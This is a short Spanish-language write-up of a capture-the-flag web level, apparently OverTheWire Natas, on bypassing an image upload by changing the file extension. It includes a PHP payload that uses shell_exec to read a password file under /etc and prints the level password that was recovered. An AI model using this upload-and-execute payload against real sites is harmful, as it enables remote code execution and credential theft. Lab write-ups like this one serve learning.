encontramos una pagina para subir imagenes, inspeccionando el codigo fuente notamos esta linea de aca![[Pasted image 20241015222603.png]]
vemos que automaticamente se le asigna a la imagen un nombre predeterminado con extension jpg
Si nosotros subimos algun archivo con codigo php y luego modificamos la extension en ese valor, podremos inyectar un archivo php y que se corra el codigo al abrir el archivo.

<?php

$salida = shell_exec('cat /etc/natas_webpass/natas13');

echo "<pre>$salida</pre>";

?>
(podemos tambien subir un archivo en bash o lo que sepamos que pueda correr el server)

tenemos el siguiente codigo php y lo subimos a la pagina
![[Pasted image 20241015222821.png]]
modificando la extension
![[Pasted image 20241015222845.png]]
y vemos la password al abrir el directorio trbs5pCjCrkuSknBBKHhaBxq6Wm1j3LC



